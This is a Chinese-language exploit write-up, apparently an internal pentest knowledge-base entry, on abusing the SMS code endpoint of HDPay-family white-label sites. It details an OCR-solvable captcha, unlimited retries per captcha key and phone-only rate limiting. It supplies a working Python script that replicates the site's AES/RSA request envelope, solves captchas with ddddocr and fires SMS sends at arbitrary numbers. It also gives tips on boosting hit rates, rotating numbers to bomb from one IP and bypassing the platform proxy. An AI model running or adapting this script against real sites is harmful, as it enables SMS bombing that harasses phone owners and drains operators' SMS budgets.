# HDPay 系白标站 smsCode 发码链路：图形码 OCR 绕过 + 同 key 无限试错 + 限频仅按手机号

> 通用化：`<HOST>` 为目标主站（入口 `/pc.html` → iframe `/index.html`），`<phone>` 为 11 位本地手机号。
> 密钥与信封参数一律从目标本站 bundle 现取，不要跨站套用。

## 1. 结论

短信发码接口的人机校验是**可自动化的弱校验**，三个缺陷叠加：

| # | 缺陷 | 现象 |
|---|---|---|
| A | 图形码是低复杂度 GIF（4 帧、115x42、4 位 `[0-9a-z]`） | ddddocr/CTC 可离线识别，成本≈0 |
| B | 同一 `key` 的错误尝试**无次数上限、不失效** | 同一 UUID 连续提交 30+ 次错码仍是「图形验证码不正确」，命中才 SUCCESS |
| C | 发送限频**只绑定手机号，不看来源 IP** | 同号 84s 内拒、~6m39s 恢复；换号 44s 后即 SUCCESS |

后果：任意有效格式手机号可被脚本化触发短信下发（短信轰炸、短信服务商额度消耗、骚扰）。
**不成立**：账号接管（未取到 token）、以发码响应做账号枚举（响应无存在性差异）。

与同族站点差异（重要，别混判）：

- 本目标是「短信通道**有**图形码，但图形码可刷」；
- 有的同族站点是「短信通道图形码真校验、邮件通道直接不校验」（见 kb#39495）；
- 还有的是「/auth/register/check/{account}/{code} 校验侧无次数限制」（见 kb#39523）。
换站时先做判别，别把三种情况写成一条。

## 2. 前置条件

| 项 | 要求 |
|---|---|
| 网络 | **必须直连**：本环境经平台代理对该目标 502，`curl --noproxy '*'` / `requests.Session().trust_env=False`，否则全程假阴性 |
| 协议 | 已复刻本站 `encrypt-key` 信封（AES-256-ECB-PKCS7 + RSA PKCS1v15），公钥/私钥从本站 bundle 现取（kb#39485） |
| 工具 | python3 + requests + pycryptodome + ddddocr（或自带 CTC 解码） |
| 目标 | 任意 **11 位本地号**；带国家码会回「号码不可用」 |
| 凭据 | 无需账号 / Cookie / Token |

## 3. 关键接口

全部走信封 `POST https://<HOST>/api/<随机32位GUID>`，内层 `method=GET`：

```
path=/auth/captcha2Base64                      params={"key":"<自造UUID>"}
path=/auth/register/send/smsCode/<phone>       params={"code":"<候选>","key":"<同一UUID>"}
path=/auth/register/check/<phone>/<code>       （校验侧，有 6 次锁定，别混淆）
```

信封格式（缺一即 403）：

```
POST /api/<GUID>
Content-Type: application/json
reqid: <与明文内 reqid 相同的 GUID>
encrypt-key: base64( RSA_PKCS1v15( API_PUBLIC_KEY, base64(aesKey) ) )
body:        base64( AES-256-ECB-PKCS7( aesKey, 明文JSON ) )
```

`aesKey` = 32 位随机 ASCII。响应是 base64 的 RSA 密文，按私钥位数分块 PKCS1_v1_5 解密后拼接，再 `urldecode`（`+` 还原成空格）。

## 4. 判据表

| 观察 | 结论 |
|---|---|
| `captcha2Base64` 返回 4 帧 GIF、4 位小写字母数字 | 图形码可离线解，攻击成本≈0 |
| 同一 `key` 提交 N 次（N>30）错码，仍回「图形验证码不正确」而非「已过期/已失效」 | key 不随错误失效，可枚举候选 → 缺陷 B 成立 |
| 正确候选 → `{"code":200,"message":"SUCCESS"}` | 真实下发成功 |
| 同号距上次成功 ~84s → `{"code":500,"message":"短信验证码发送太频繁"}`，~6m39s 恢复 | 存在按号限频 |
| 换另一号码，距上一号码成功仅 44s → SUCCESS | 限频键 = 手机号，不含 IP → 可单出口滚动轰炸 |
| `/auth/register/check/{phone}/{code}` 第 6 次错码 → 「验证码错误次数过多，请稍后重新获取」 | 校验侧有锁（≥8.8 分钟），但**不阻断向其他号码发码** |

## 5. 参考实现（骨架，按本站参数改字段）

```python
import base64, json, random, string, uuid, urllib.parse, re
import requests, urllib3
from Crypto.Cipher import AES, PKCS1_v1_5
from Crypto.PublicKey import RSA
from Crypto.Util.Padding import pad
import ddddocr
urllib3.disable_warnings()

HOST = "https://<HOST>"
t = open("index.js", encoding="utf-8", errors="ignore").read()
PUB  = RSA.import_key(base64.b64decode(re.search(r'API_PUBLIC_KEY",?"([^"]+)"',  t).group(1)))
PRIV = RSA.import_key(base64.b64decode(re.search(r'API_PRIVATE_KEY",?"([^"]+)"', t).group(1)))
ocr  = ddddocr.DdddOcr(show_ad=False)

def call(path, params=None):
    key   = ''.join(random.choice(string.ascii_letters + string.digits) for _ in range(32))
    reqid = uuid.uuid4().hex.upper()
    pt    = json.dumps({"method": "GET", "path": path, "params": params or {}},
                       separators=(',', ':'), ensure_ascii=False).encode()
    body  = base64.b64encode(AES.new(key.encode(), AES.MODE_ECB).encrypt(pad(pt, 16))).decode()
    ek    = base64.b64encode(PKCS1_v1_5.new(PUB).encrypt(base64.b64encode(key.encode()))).decode()
    r = requests.post(f"{HOST}/api/{uuid.uuid4().hex.upper()}", data=body,
                      headers={"Content-Type": "application/json", "reqid": reqid,
                               "encrypt-key": ek, "User-Agent": "<ARTEX_UA>"},
                      verify=False, timeout=25, proxies={"http": None, "https": None})
    raw = base64.b64decode((r.text or "").strip() or b"")
    ci, out = PKCS1_v1_5.new(PRIV), b""
    step = PRIV.size_in_bits() // 8
    for i in range(0, len(raw), step):
        out += ci.decrypt(raw[i:i+step], b"__FAIL__")
    return urllib.parse.unquote(out.decode(errors="replace").replace("+", "%20"))

def get_captcha():
    k = str(uuid.uuid4()).upper()
    resp = call("/auth/captcha2Base64", {"key": k})
    gif = base64.b64decode(resp.split("base64,", 1)[1].strip().rstrip('"'))
    # 4 帧 GIF，115x42，字符集 [0-9a-z]，强制长度 4
    return k, ocr.classification(gif)   # 生产用多帧投票/beam 候选

def send(k, code, phone):
    return call(f"/auth/register/send/smsCode/{phone}", {"code": code, "key": k})

# 主流程：取 key 一次 → 候选列表逐个提交（同一 key 有效）→ 命中 SUCCESS
k, cand = get_captcha()
for c in [cand] + [cand[::-1], cand.replace('o','0').replace('l','1')]:
    r = send(k, c, "<phone>")
    print(c, r)
    if '"code":200' in r:
        break
```

注：OCR 单次 top1 常错是常态，靠「同一 key 可无限重试 + 多候选」补齐；如果要更稳，实现 4 帧 CTC 强制长度=4 的 beam search 取 top-50 候选，通常数百次内命中。

## 6. 失败排查

| 现象 | 原因 / 处理 |
|---|---|
| 502 / 000 / TLS EOF | 走了平台代理；必须 `--noproxy '*'` 或 `trust_env=False` |
| 403「H5非法请求」/「错误请求-10」 | 信封不对：AES 用了 CBC/带 IV、`encrypt-key` 传了 hex 而非 base64、`reqid` 与明文不一致 |
| 「号码不可用」 | 带国家码了，改用 11 位本地号 |
| 「图形验证码不正确」一直不中 | 候选不够多（key 本身有效，可继续试）；确认解码字符集是小写 `[0-9a-z]` |
| 「图形验证码已过期」 | 本站该通道已修好，key 有了有效期 → 缺陷 B 不成立 |
| 「短信验证码发送太频繁」 | 同号窗口内，属正常限频，不代表利用失败；换号或等待 |
| 解出乱码 | 漏 `urldecode`；或私钥位数变了（换站必须重读），分块长度按 `size_in_bits//8` |

## 7. 影响与升级路径

- 直接可做：任意号短信轰炸（成本消耗 + 骚扰）；可作为「目标可达 / 手机号有效性」的轻量 oracle。
- 未成立：账号接管（password grant 对已锁/已注册号均只回错误，无 40101/accessToken）。
- 可进一步测（需另行授权）：同一信封下的 `/auth/register/check/{phone}/{code}` 校验侧锁定绕行、`/auth/oauth/token` password grant 的失败计数维度（是否也只看手机号）。